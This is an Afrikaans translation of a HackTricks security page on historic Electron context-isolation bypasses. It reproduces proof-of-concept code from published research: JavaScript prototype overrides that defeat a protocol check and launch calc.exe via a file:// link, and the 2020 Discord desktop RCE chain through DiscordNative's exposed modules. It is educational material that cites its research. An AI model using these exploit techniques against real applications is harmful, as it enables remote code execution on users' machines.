# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>Electron-contextIsolation-RCE via preload-kode

{{#include ../../banners/hacktricks-training.md}}

Dit is **historiese kettings** waarin preload-kode JavaScript-intrinsieke funksies of bevoorregte API's met aanvallerbeheerde renderer-inhoud gedeel het. Wanneer konteksisolering geaktiveer is, het preload en die bladsy gewoonlik afsonderlike JavaScript-omgewings, dus beïnvloed prototipe-oorheersings in die bladsy nie outomaties preload-objekte nie. Valideer die ketting teen die presiese Electron-/toepassingsweergawe en brugimplementering.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Voorbeeld 1

Voorbeeld uit [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Hierdie kode maak http(s)-skakels met die verstekblaaier oop:

![Electron-contextIsolation-RCE via preload-kode - Voorbeeld 1: Hierdie kode maak http(s)-skakels met die verstekblaaier oop](<../../images/image (768).png>)

In die betrokke historiese toepassing kon 'n navigasie na 'n plaaslike lêer, soos `file:///C:/Windows/System32/calc.exe`, 'n OS-beginpad bereik; `SAFE_PROTOCOLS.indexOf` was bedoel om dit te voorkom.

'n Aanvaller kon dus hierdie JS-kode via XSS of arbitrêre bladsynavigasie invoeg:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Aangesien die oproep na `SAFE_PROTOCOLS.indexOf` altyd 1337 sal teruggee, kan die aanvaller die beskerming omseil en calc uitvoer. Finale uitbuiting:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Gaan die oorspronklike skyfies na vir ander maniere om programme uit te voer sonder 'n toestemmingsversoek.<sup>[[1]](#references)</sup>

Die historiese Discord-ketting het ook die laai van UNC-styl `file://127.0.0.1/electron/rce.jar` as 'n ander moontlike uitvoeringspad oorweeg; valideer of dit bereikbaar is op die presiese Windows-/Electron-bouweergawe.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Voorbeeld 2: RCE in die Discord-toepassing

Voorbeeld uit [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Toe ek die preload-skripte nagegaan het, het ek gevind dat Discord die funksie wat toelaat dat sommige toegelate modules via `DiscordNative.nativeModules.requireModule('MODULE-NAME')` aangeroep word, aan die webblad blootstel.\
Hier kon ek nie modules gebruik wat direk vir RCE aangewend kan word nie, soos die _child_process_ -module, maar ek **het kode gevind waarmee RCE bereik kan word deur die ingeboude JavaScript-metodes te oorheers** en die uitvoering van die blootgestelde module te beïnvloed.

Hier volg die PoC. Ek kon bevestig dat die **calc** -toepassing **opgespring** het toe ek die funksie **`getGPUDriverVersions` aanroep** , wat in die module genaamd "_discord_utils_" gedefinieer is, vanuit devTools, terwyl ek **`RegExp.prototype.test` en `Array.prototype.join` oorheers**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Die `getGPUDriverVersions`-funksie probeer die program uitvoer deur die "_execa_"-biblioteek te gebruik, soos volg:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Gewoonlik probeer _execa_ "_nvidia-smi.exe_" uitvoer, wat in die `nvidiaSmiPath`-veranderlike gespesifiseer word; vanweë die oorheerste `RegExp.prototype.test` en `Array.prototype.join`, **die argument word vervang met "**_**calc**_**" tydens die _execa**_ **se interne verwerking**.

Die argument word spesifiek vervang deur die opdragresolusie- en argumentverwerkingspaaie in die historiese `cross-spawn`-ontleder te beïnvloed.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Electron: Misbruik van die gebrek aan konteksisolering - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE in Discord se rekenaartoepassing](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — konteksisolasie](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [`node-cross-spawn`-ontlederhersiening en presiese paaie wat deur die ketting gebruik word (reëls 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
